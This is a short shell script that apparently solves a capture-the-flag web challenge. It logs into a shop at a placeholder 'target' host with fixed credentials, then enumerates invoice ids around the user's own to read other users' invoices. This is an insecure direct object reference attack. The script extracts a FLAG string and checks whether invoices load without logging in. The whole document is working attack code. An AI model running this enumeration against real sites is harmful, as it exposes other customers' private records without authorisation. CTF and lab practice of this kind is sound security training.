cd "$(mktemp -d)"
curl -s -c jar -d "user=mia&password=mia123" http://target/login
low=$(curl -s -b jar http://target/invoices | grep -o 'id=[0-9]*' | cut -d= -f2 | sort -n | head -1)
for i in $(seq $((low - 5)) $((low + 45))); do curl -s -b jar "http://target/invoice?id=$i"; done > pages
echo "invoice=$(grep -o 'FLAG{[0-9a-f]*}' pages)"
curl -s "http://target/invoice?id=$low" | grep -q '<td>' && echo "the shop works without logging in" >&2
